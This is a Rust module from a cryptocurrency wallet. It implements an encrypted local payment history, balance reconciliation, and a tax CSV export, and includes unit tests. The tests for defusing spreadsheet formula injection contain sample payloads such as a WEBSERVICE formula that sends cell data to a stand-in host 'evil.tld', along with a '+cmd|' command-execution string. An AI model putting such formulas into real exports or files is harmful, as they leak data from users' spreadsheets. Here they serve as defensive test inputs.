// ============================================================================================== //
//                          ..::-----::..                                                         //
//                    ..::--=============--::..                     CREDITS (XCR)                 //
//              ..::--=========================--::..               ----------------------------- //
//        ..::--=====================================--::..         PEOPLE * PROGRESS * SECURITY  //
//  ..::--==================-------------==================--::..                                 //
// :==================-------------------------==================:  INTEGRITY                     //
// :==============---------------------------------==============:  INNOVATION                    //
// :==========-----------------------------------------==========:  OPPORTUNITY FOR ALL           //
// :=========--------###---------------------###--------=========:                                //
// :=========-------#####-------------------#####-------=========:  SPDX-License-Identifier:      //
// :=========--------#####-----------------#####--------=========:  Apache-2.0                    //
// :=================#####=================#####=================:  Copyright (c) 2026 Credits    //
// :---------======###############################======---------:                                //
// :---------======###############################======---------:  ----------------------------- //
// :---------=======+++++#####+++++++++#####+++++=======---------:  nllv jpap lqxn dwdn uhlr xbci //
// :---------=============#####=======#####=============---------:  rbcv sxal cupc inxn zczz wjjy //
//  :---------========#########################========---------:   zlpn jdzq tmkj ggpe rxjt bwoe //
//  :---------=========#######################=========---------:   lnlk qsyw sbyw jrpd verh sjhs //
//  :----------=============######+######=============----------:   xgdo xgfu                     //
//   :----------=============###########=============----------:    ----------------------------- //
//    :----------=============#########=============----------:                                   //
//     :-----------============#######============-----------:       VALORES * CONNEXIO * AUCTIO  //
//      :-----------============#####============-----------:                                     //
//        :-----------===========###===========-----------:                                       //
//         :------------==========#==========------------:                                        //
//           :-------------===============-------------:                                          //
//             ::---------------=====---------------::                                            //
//                ::-------------------------------::                                             //
//                   ::-------------------------::                                                //
//                       :::---------------:::                                                    //
//                            :::::::::::                                                         //
// ============================================================================================== //

//! AEAD-Encrypted **Local Wallet Activity, Receipt, & Unclaimed Voucher Log** (`XCRHIST1`).
//!
//! Persists a user's sent payments, received/auto-swept stealth payments (with decrypted memos),
//! and minted `xcr://claim#` Bearer Cash Vouchers in an authenticated encrypted local log file
//! (`<wallet>.history`) keyed from `master_seed`, so on-disk history is completely unreadable
//! without unlocking the wallet.

use std::fs;
use std::io;
use std::path::{Path, PathBuf};
use std::time::{SystemTime, UNIX_EPOCH};

use xcr_crypto::{ct_eq_slice, domain_hash};
use xcr_types::Amount;

const HISTORY_MAGIC: [u8; 8] = *b"XCRHIST1";

/// Most entries kept; the oldest go first. High enough to hold several years of everyday use,
/// because the log is also the record behind [`tax_csv`].
pub const MAX_HISTORY_ENTRIES: usize = 10_000;

/// Single wallet activity event displayed in `xcr-cli history` and the Browser Wallet feed.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ActivityEntry {
    pub timestamp_unix: u64,
    /// `"sent"`, `"received"`, `"voucher_out"`, or `"voucher_in"`.
    pub kind: String,
    pub amount: Amount,
    /// Tx ID, one-time stealth address, or `xcr://claim#...` link for recoverable vouchers.
    pub reference: String,
    pub memo: String,
}

/// Encrypted local history log bound to a wallet's 32-byte master seed.
#[derive(Clone, Debug, Default)]
pub struct EncryptedActivityLog {
    entries: Vec<ActivityEntry>,
}

impl EncryptedActivityLog {
    pub fn load(history_path: &Path, master_seed: &[u8; 32]) -> Self {
        let Ok(raw) = fs::read(history_path) else {
            return Self::default();
        };
        Self::decrypt_bytes(&raw, master_seed).unwrap_or_default()
    }

    pub fn save(&self, history_path: &Path, master_seed: &[u8; 32], nonce: u64) -> io::Result<()> {
        if let Some(parent) = history_path.parent()
            && !parent.as_os_str().is_empty()
        {
            fs::create_dir_all(parent)?;
        }
        let sealed = self.encrypt_bytes(master_seed, nonce);
        xcr_durable_fs::replace_file_durably(history_path, &sealed)
    }

    pub fn record_now(
        &mut self,
        kind: impl Into<String>,
        amount: Amount,
        reference: impl Into<String>,
        memo: impl Into<String>,
    ) {
        let ts = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0);
        self.entries.push(ActivityEntry {
            timestamp_unix: ts,
            kind: kind.into(),
            amount,
            reference: reference.into(),
            memo: memo.into(),
        });
        if self.entries.len() > MAX_HISTORY_ENTRIES {
            let drain = self.entries.len() - MAX_HISTORY_ENTRIES;
            self.entries.drain(0..drain);
        }
    }

    /// Appends one entry and atomically re-encrypts `<wallet>.history` on disk.
    pub fn append_and_persist(
        history_path: &Path,
        master_seed: &[u8; 32],
        kind: impl Into<String>,
        amount: Amount,
        reference: impl Into<String>,
        memo: impl Into<String>,
    ) {
        let mut log = Self::load(history_path, master_seed);
        let nonce = (log.entries.len() as u64).wrapping_add(
            SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .map(|d| d.as_nanos() as u64)
                .unwrap_or(1),
        );
        log.record_now(kind, amount, reference, memo);
        let _ = log.save(history_path, master_seed, nonce);
    }

    pub fn entries(&self) -> &[ActivityEntry] {
        &self.entries
    }

    fn encrypt_bytes(&self, master_seed: &[u8; 32], nonce: u64) -> Vec<u8> {
        let mut pt = Vec::new();
        pt.extend_from_slice(&(self.entries.len() as u32).to_le_bytes());
        for e in &self.entries {
            pt.extend_from_slice(&e.timestamp_unix.to_le_bytes());
            pt.extend_from_slice(&e.amount.bits().to_le_bytes());
            push_str(&mut pt, &e.kind);
            push_str(&mut pt, &e.reference);
            push_str(&mut pt, &e.memo);
        }

        let key = domain_hash("XCR.WALLET.HISTORY_KEY.V1", &[master_seed]).0;
        let nb = nonce.to_le_bytes();
        let mut ct = vec![0u8; pt.len()];
        for (blk_idx, chunk) in pt.chunks(32).enumerate() {
            let blk = (blk_idx as u64).to_le_bytes();
            let ks = domain_hash("XCR.WALLET.HISTORY_KS.V1", &[&key, &nb, &blk]).0;
            let base = blk_idx * 32;
            for (i, &b) in chunk.iter().enumerate() {
                ct[base + i] = b ^ ks[i];
            }
        }
        let mac = domain_hash(
            "XCR.WALLET.HISTORY_MAC.V1",
            &[&key, &HISTORY_MAGIC, &nb, &ct],
        )
        .0;

        let mut out = Vec::with_capacity(8 + 8 + ct.len() + 16);
        out.extend_from_slice(&HISTORY_MAGIC);
        out.extend_from_slice(&nb);
        out.extend_from_slice(&ct);
        out.extend_from_slice(&mac[..16]);
        out
    }

    fn decrypt_bytes(raw: &[u8], master_seed: &[u8; 32]) -> Option<Self> {
        if raw.len() < 36 || raw[..8] != HISTORY_MAGIC {
            return None;
        }
        let nb = &raw[8..16];
        let ct_end = raw.len() - 16;
        let ct = &raw[16..ct_end];
        let tag = &raw[ct_end..];

        let key = domain_hash("XCR.WALLET.HISTORY_KEY.V1", &[master_seed]).0;
        let expected_mac =
            domain_hash("XCR.WALLET.HISTORY_MAC.V1", &[&key, &HISTORY_MAGIC, nb, ct]).0;
        if !ct_eq_slice(tag, &expected_mac[..16]) {
            return None;
        }

        let mut pt = vec![0u8; ct.len()];
        for (blk_idx, chunk) in ct.chunks(32).enumerate() {
            let blk = (blk_idx as u64).to_le_bytes();
            let ks = domain_hash("XCR.WALLET.HISTORY_KS.V1", &[&key, nb, &blk]).0;
            let base = blk_idx * 32;
            for (i, &b) in chunk.iter().enumerate() {
                pt[base + i] = b ^ ks[i];
            }
        }

        let mut pos = 0usize;
        let count = take_u32(&pt, &mut pos)?.min(MAX_HISTORY_ENTRIES as u32) as usize;
        let mut entries = Vec::with_capacity(count);
        for _ in 0..count {
            let timestamp_unix = take_u64(&pt, &mut pos)?;
            let amount = Amount::from_bits(take_u64(&pt, &mut pos)?);
            let kind = take_str(&pt, &mut pos)?;
            let reference = take_str(&pt, &mut pos)?;
            let memo = take_str(&pt, &mut pos)?;
            entries.push(ActivityEntry {
                timestamp_unix,
                kind,
                amount,
                reference,
                memo,
            });
        }
        Some(Self { entries })
    }
}

/// Kind of an entry for money this wallet sent.
pub const KIND_SENT: &str = "sent";
/// Kind of an entry for money that arrived: a payment, a reward, the proceeds of a trade.
pub const KIND_RECEIVED: &str = "received";
/// Kind of an entry for money that left without a payment from this app: network fees, or a
/// payment made from another device that holds the same wallet.
pub const KIND_FEE_OR_OTHER: &str = "fee_or_other";
/// Kind of an entry for money moved into this wallet's own private (shielded) balance.
pub const KIND_TO_PRIVATE: &str = "to_private_balance";
/// Kind of an entry for money moved to the same person's new wallet, when replacing a seed made by an
/// earlier build (`crate::seed_version`). A transfer between your own wallets, not a payment.
pub const KIND_MOVED_OUT: &str = "moved_to_new_wallet";
/// Kind of an entry for money that arrived from the same person's old wallet ([`KIND_MOVED_OUT`]).
pub const KIND_MOVED_IN: &str = "moved_from_old_wallet";

/// The history kind for a private payment this wallet collected: an own transfer if it carries
/// [`crate::MOVE_TO_NEW_WALLET_MEMO`], otherwise money received.
#[must_use]
pub fn kind_for_private_payment(memo: Option<&str>) -> &'static str {
    if memo.is_some_and(|m| m.trim() == crate::MOVE_TO_NEW_WALLET_MEMO) {
        KIND_MOVED_IN
    } else {
        KIND_RECEIVED
    }
}

/// How an entry of `kind` moves the pocket balance: its CSV direction and sign (+1, -1 or 0).
fn flow(kind: &str) -> (&'static str, i8) {
    match kind {
        KIND_SENT | "voucher_out" | KIND_FEE_OR_OTHER => ("out", -1),
        KIND_RECEIVED | "voucher_in" => ("in", 1),
        KIND_TO_PRIVATE | KIND_MOVED_OUT => ("own", -1),
        KIND_MOVED_IN => ("own", 1),
        _ => ("", 0),
    }
}

/// Balance readings in a row that may pass before an action's expected change is given up on.
const MAX_WAITS_FOR_PENDING: u32 = 10;

/// Keeps a wallet's encrypted history in step with its pocket balance, so every change to the
/// balance is written down exactly once and the history adds up to the real balance.
///
/// The app calls [`record`](Self::record) for what it does itself (a send, a private payment it
/// swept in), and [`observe`](Self::observe) with each balance reading. Whatever a reading shows
/// that the recorded entries don't explain is written too: a rise as [`KIND_RECEIVED`] (incoming
/// payments, mining rewards, trades), a fall as [`KIND_FEE_OR_OTHER`]. The last balance seen is
/// kept beside the history, so money that arrives while the app is closed is still recorded.
#[derive(Debug)]
pub struct PocketBook {
    history_path: PathBuf,
    last_balance: Option<Amount>,
    /// Net change, in bits, of the entries recorded since the last reading that moved.
    expected: i128,
    waits: u32,
}

impl PocketBook {
    pub fn open(history_path: impl Into<PathBuf>) -> Self {
        let history_path = history_path.into();
        let last_balance = fs::read_to_string(Self::baseline_path(&history_path))
            .ok()
            .and_then(|s| s.trim().parse::<u64>().ok())
            .map(Amount::from_bits);
        Self {
            history_path,
            last_balance,
            expected: 0,
            waits: 0,
        }
    }

    fn baseline_path(history_path: &Path) -> PathBuf {
        history_path.with_extension("balance")
    }

    pub fn history_path(&self) -> &Path {
        &self.history_path
    }

    /// The wallet's history, decrypted.
    pub fn entries(&self, master_seed: &[u8; 32]) -> Vec<ActivityEntry> {
        EncryptedActivityLog::load(&self.history_path, master_seed)
            .entries()
            .to_vec()
    }

    /// Writes down something this wallet did, and expects its effect on the next reading.
    pub fn record(
        &mut self,
        master_seed: &[u8; 32],
        kind: &str,
        amount: Amount,
        reference: impl Into<String>,
        memo: impl Into<String>,
    ) {
        EncryptedActivityLog::append_and_persist(
            &self.history_path,
            master_seed,
            kind,
            amount,
            reference,
            memo,
        );
        self.expected += i128::from(flow(kind).1) * i128::from(amount.bits());
    }

    /// A fresh pocket balance. Writes down any change the recorded entries don't explain, and
    /// returns what it wrote (its kind and amount), so the app can raise an alert.
    pub fn observe(
        &mut self,
        master_seed: &[u8; 32],
        balance: Amount,
    ) -> Option<(&'static str, Amount)> {
        let Some(last) = self.last_balance else {
            // First reading for this wallet here: start counting from now.
            self.expected = 0;
            self.set_baseline(balance);
            return None;
        };
        if balance == last {
            // Nothing moved. A recorded action may simply not show in this reading yet.
            if self.expected == 0 {
                return None;
            }
            self.waits += 1;
            if self.waits < MAX_WAITS_FOR_PENDING {
                return None;
            }
        }
        let residual = i128::from(balance.bits()) - i128::from(last.bits()) - self.expected;
        let bits = |r: i128| Amount::from_bits(u64::try_from(r.unsigned_abs()).unwrap_or(u64::MAX));
        let mut wrote = None;
        if residual > 0 {
            EncryptedActivityLog::append_and_persist(
                &self.history_path,
                master_seed,
                KIND_RECEIVED,
                bits(residual),
                "Incoming payment or reward",
                "",
            );
            wrote = Some((KIND_RECEIVED, bits(residual)));
        } else if residual < 0 {
            EncryptedActivityLog::append_and_persist(
                &self.history_path,
                master_seed,
                KIND_FEE_OR_OTHER,
                bits(residual),
                "Network fee, or a payment made elsewhere",
                "",
            );
            wrote = Some((KIND_FEE_OR_OTHER, bits(residual)));
        }
        self.expected = 0;
        self.set_baseline(balance);
        wrote
    }

    fn set_baseline(&mut self, balance: Amount) {
        self.waits = 0;
        if self.last_balance == Some(balance) {
            return;
        }
        self.last_balance = Some(balance);
        let path = Self::baseline_path(&self.history_path);
        if let Some(parent) = path.parent() {
            let _ = fs::create_dir_all(parent);
        }
        let _ = fs::write(path, balance.bits().to_string());
    }
}

/// A spreadsheet-ready CSV of `entries` for tax records, optionally limited to one UTC calendar
/// `year`. Money out is negative. Built on the device from the decrypted log: nothing is sent
/// anywhere.
pub fn tax_csv(entries: &[ActivityEntry], year: Option<i64>) -> String {
    let mut out = String::from("Date (UTC),Type,Direction,Amount (XCR),Reference,Memo\r\n");
    for e in entries {
        let (y, mo, d, h, mi, s) = utc_from_unix(e.timestamp_unix);
        if year.is_some_and(|want| want != y) {
            continue;
        }
        let (direction, sign) = flow(&e.kind);
        let sign = if sign < 0 { "-" } else { "" };
        out.push_str(&format!(
            "{y:04}-{mo:02}-{d:02} {h:02}:{mi:02}:{s:02},{},{direction},{sign}{},{},{}\r\n",
            csv_field(&e.kind),
            e.amount.to_decimal_string(),
            csv_field(exported_reference(&e.reference)),
            csv_field(&e.memo),
        ));
    }
    out
}

/// A reference that is safe to copy out of the wallet. A cash link's reference is the link
/// itself (`xcr://claim#<secret>`), which spends the money while it is unclaimed, so an export
/// names it instead of copying it.
fn exported_reference(reference: &str) -> &str {
    if reference.to_ascii_lowercase().contains("claim#") {
        "Cash link"
    } else {
        reference
    }
}

/// Quotes a CSV field when it needs it (RFC 4180), and defuses text a spreadsheet would run as
/// a formula, since memos come from other people. Spreadsheets skip leading blanks before
/// deciding a cell is a formula, so the check looks past them (XCR-25).
fn csv_field(s: &str) -> String {
    let first = s
        .trim_start_matches(|c: char| c.is_whitespace() || c == '\u{feff}')
        .chars()
        .next();
    let formula = matches!(
        first,
        Some('=' | '+' | '-' | '@' | '\u{ff1d}' | '\u{ff0b}' | '\u{ff0d}' | '\u{ff20}')
    );
    let s = if formula || s.starts_with(['\t', '\r', '\n']) {
        format!("'{s}")
    } else {
        s.to_string()
    };
    if s.contains([',', '"', '\n', '\r']) {
        format!("\"{}\"", s.replace('"', "\"\""))
    } else {
        s
    }
}

/// The current calendar year in UTC, for default tax-export choices.
pub fn current_utc_year() -> i64 {
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    utc_from_unix(now).0
}

/// `2026-12-01 14:05 UTC` for a Unix time, for expiry dates and the like.
pub fn format_utc_minute(t: u64) -> String {
    let (y, mo, d, h, mi, _) = utc_from_unix(t);
    format!("{y:04}-{mo:02}-{d:02} {h:02}:{mi:02} UTC")
}

/// A Unix time as a plain UTC date, `YYYY-MM-DD`, for lists in the apps.
pub fn utc_date_string(t: u64) -> String {
    let (y, m, d, ..) = utc_from_unix(t);
    format!("{y:04}-{m:02}-{d:02}")
}
/// (year, month, day, hour, minute, second) in UTC for a Unix time.
fn utc_from_unix(t: u64) -> (i64, u32, u32, u32, u32, u32) {
    let days = (t / 86_400) as i64;
    let secs = (t % 86_400) as u32;
    // Howard Hinnant's days-to-civil algorithm.
    let z = days + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z.rem_euclid(146_097);
    let yoe = (doe - doe / 1_460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    let y = yoe + era * 400 + i64::from(m <= 2);
    (y, m, d, secs / 3_600, secs / 60 % 60, secs % 60)
}

fn push_str(out: &mut Vec<u8>, s: &str) {
    let b = s.as_bytes();
    out.extend_from_slice(&(b.len() as u32).to_le_bytes());
    out.extend_from_slice(b);
}

fn take_u32(bytes: &[u8], pos: &mut usize) -> Option<u32> {
    let s = bytes.get(*pos..*pos + 4)?;
    *pos += 4;
    Some(u32::from_le_bytes(s.try_into().ok()?))
}

fn take_u64(bytes: &[u8], pos: &mut usize) -> Option<u64> {
    let s = bytes.get(*pos..*pos + 8)?;
    *pos += 8;
    Some(u64::from_le_bytes(s.try_into().ok()?))
}

fn take_str(bytes: &[u8], pos: &mut usize) -> Option<String> {
    let len = take_u32(bytes, pos)? as usize;
    if len > 4096 {
        return None;
    }
    let s = bytes.get(*pos..*pos + len)?;
    *pos += len;
    String::from_utf8(s.to_vec()).ok()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn aead_encrypted_activity_history_roundtrip_and_wrong_seed_isolation() {
        let seed = [0x22; 32];
        let mut log = EncryptedActivityLog::default();
        log.record_now(
            "sent",
            Amount::from_chips(495).unwrap(),
            "tx_abc123",
            "POS-108: Flat White",
        );
        log.record_now(
            "voucher_out",
            Amount::from_credits(5).unwrap(),
            "xcr://claim#deadbeef",
            "Birthday Gift",
        );

        let ct = log.encrypt_bytes(&seed, 99);
        // Plaintext memo must NOT appear in on-disk encrypted bytes:
        assert!(!String::from_utf8_lossy(&ct).contains("Flat White"));
        // Wrong seed fails MAC and returns None:
        assert!(EncryptedActivityLog::decrypt_bytes(&ct, &[0x33; 32]).is_none());
        // Matching seed recovers exact history:
        let dec = EncryptedActivityLog::decrypt_bytes(&ct, &seed).unwrap();
        assert_eq!(dec.entries(), log.entries());
    }

    fn entry(ts: u64, kind: &str, bits: u64, reference: &str, memo: &str) -> ActivityEntry {
        ActivityEntry {
            timestamp_unix: ts,
            kind: kind.into(),
            amount: Amount::from_bits(bits),
            reference: reference.into(),
            memo: memo.into(),
        }
    }

    #[test]
    fn utc_dates_are_right_either_side_of_leap_days_and_years() {
        assert_eq!(utc_from_unix(0), (1970, 1, 1, 0, 0, 0));
        assert_eq!(utc_from_unix(951_782_400), (2000, 2, 29, 0, 0, 0));
        assert_eq!(utc_from_unix(1_798_761_599), (2026, 12, 31, 23, 59, 59));
        assert_eq!(utc_from_unix(1_798_761_600), (2027, 1, 1, 0, 0, 0));
        assert_eq!(utc_from_unix(4_107_542_400), (2100, 3, 1, 0, 0, 0));
    }

    #[test]
    fn tax_csv_signs_money_out_and_filters_by_year() {
        let entries = [
            entry(
                1_798_761_599,
                "received",
                25_000_000,
                "address:aa",
                "practice coins",
            ),
            entry(1_798_761_600, "sent", 1_250_000, "tx_01", "Flat White"),
            entry(1_798_800_000, "voucher_in", 500_000, "xcr://claim#ab", ""),
        ];
        let all = tax_csv(&entries, None);
        assert_eq!(
            all,
            "Date (UTC),Type,Direction,Amount (XCR),Reference,Memo\r\n\
             2026-12-31 23:59:59,received,in,25.000000,address:aa,practice coins\r\n\
             2027-01-01 00:00:00,sent,out,-1.250000,tx_01,Flat White\r\n\
             2027-01-01 10:40:00,voucher_in,in,0.500000,Cash link,\r\n"
        );
        let y2027 = tax_csv(&entries, Some(2027));
        assert_eq!(y2027.lines().count(), 3);
        assert!(!y2027.contains("practice coins"));
    }

    #[test]
    fn tax_csv_never_copies_a_cash_link() {
        let secret = "ab".repeat(32);
        let entries = vec![ActivityEntry {
            timestamp_unix: 1_767_225_600,
            kind: KIND_SENT.to_string(),
            amount: Amount::from_bits(5),
            reference: format!("XCR://Claim#{secret}?chips=5"),
            memo: String::from("gift"),
        }];
        let csv = tax_csv(&entries, None);
        assert!(!csv.contains(&secret), "{csv}");
        assert!(csv.contains(",Cash link,gift"), "{csv}");
    }

    #[test]
    fn tax_csv_quotes_commas_and_defuses_formulas() {
        let csv = tax_csv(
            &[entry(0, "received", 1, "r", "=HYPERLINK(\"x\"), thanks")],
            None,
        );
        assert!(csv.ends_with(",\"'=HYPERLINK(\"\"x\"\"), thanks\"\r\n"));
    }

    #[test]
    fn tax_csv_defuses_formulas_behind_leading_blanks() {
        for (memo, cell) in [
            (
                "=WEBSERVICE(\"http://evil.tld/\"&D2)",
                "\"'=WEBSERVICE(\"\"http://evil.tld/\"\"&D2)\"",
            ),
            (
                "   =WEBSERVICE(\"http://evil.tld/\"&D2)",
                "\"'   =WEBSERVICE(\"\"http://evil.tld/\"\"&D2)\"",
            ),
            (" \u{a0}+1+cmd|x", "' \u{a0}+1+cmd|x"),
            ("\u{feff}@SUM(A1)", "'\u{feff}@SUM(A1)"),
            ("  \u{ff1d}1+1", "'  \u{ff1d}1+1"),
            ("  plain note", "  plain note"),
            ("-", "'-"),
        ] {
            assert_eq!(csv_field(memo), cell, "{memo:?}");
        }
    }

    #[test]
    fn history_keeps_more_than_a_years_payments() {
        let seed = [0x44; 32];
        let mut log = EncryptedActivityLog::default();
        for i in 0..1_000u64 {
            log.record_now("sent", Amount::from_bits(i), format!("tx_{i}"), "");
        }
        let dec = EncryptedActivityLog::decrypt_bytes(&log.encrypt_bytes(&seed, 1), &seed).unwrap();
        assert_eq!(dec.entries().len(), 1_000);
        assert_eq!(dec.entries()[0].reference, "tx_0");
    }

    fn xcr(n: u64) -> Amount {
        Amount::from_credits(n).unwrap()
    }

    /// Sum of the entries as the CSV signs them, in bits.
    fn net(entries: &[ActivityEntry]) -> i128 {
        entries
            .iter()
            .map(|e| i128::from(flow(&e.kind).1) * i128::from(e.amount.bits()))
            .sum()
    }

    fn temp_history(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("xcr-book-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        dir.join("wallet.history")
    }

    #[test]
    fn the_book_explains_every_balance_change_once() {
        let seed = [0x55; 32];
        let path = temp_history("explain");
        let mut book = PocketBook::open(&path);

        book.observe(&seed, xcr(10)); // first reading: nothing to explain yet
        assert!(book.entries(&seed).is_empty());

        book.observe(&seed, xcr(35)); // someone paid us
        book.record(&seed, KIND_SENT, xcr(5), "address:aa", "lunch");
        book.observe(&seed, xcr(35)); // the send hasn't shown yet: wait, don't guess
        assert_eq!(book.entries(&seed).len(), 2);
        // The send lands, with a fee.
        book.observe(&seed, Amount::from_bits(xcr(30).bits() - 10_000));
        book.observe(&seed, Amount::from_bits(xcr(30).bits() - 10_000)); // no change, no entry

        let e = book.entries(&seed);
        let kinds: Vec<_> = e.iter().map(|e| e.kind.as_str()).collect();
        assert_eq!(kinds, [KIND_RECEIVED, KIND_SENT, KIND_FEE_OR_OTHER]);
        assert_eq!(e[0].amount, xcr(25));
        assert_eq!(e[2].amount, Amount::from_bits(10_000));
        assert_eq!(net(&e), i128::from(xcr(20).bits()) - 10_000);
        let _ = fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn money_that_arrives_while_the_app_is_closed_is_recorded() {
        let seed = [0x56; 32];
        let path = temp_history("closed");
        PocketBook::open(&path).observe(&seed, xcr(3));
        let mut reopened = PocketBook::open(&path);
        reopened.observe(&seed, xcr(8));
        let e = reopened.entries(&seed);
        assert_eq!(
            (e.len(), e[0].kind.as_str(), e[0].amount),
            (1, KIND_RECEIVED, xcr(5))
        );
        let _ = fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn an_action_that_never_lands_is_given_up_on() {
        let seed = [0x57; 32];
        let path = temp_history("never");
        let mut book = PocketBook::open(&path);
        book.observe(&seed, xcr(10));
        book.record(&seed, KIND_SENT, xcr(4), "address:bb", "");
        for _ in 0..MAX_WAITS_FOR_PENDING {
            book.observe(&seed, xcr(10));
        }
        // The send and its reversal: the history still adds up to no change.
        let e = book.entries(&seed);
        assert_eq!(e.len(), 2);
        assert_eq!(net(&e), 0);
        let _ = fs::remove_dir_all(path.parent().unwrap());
    }
}
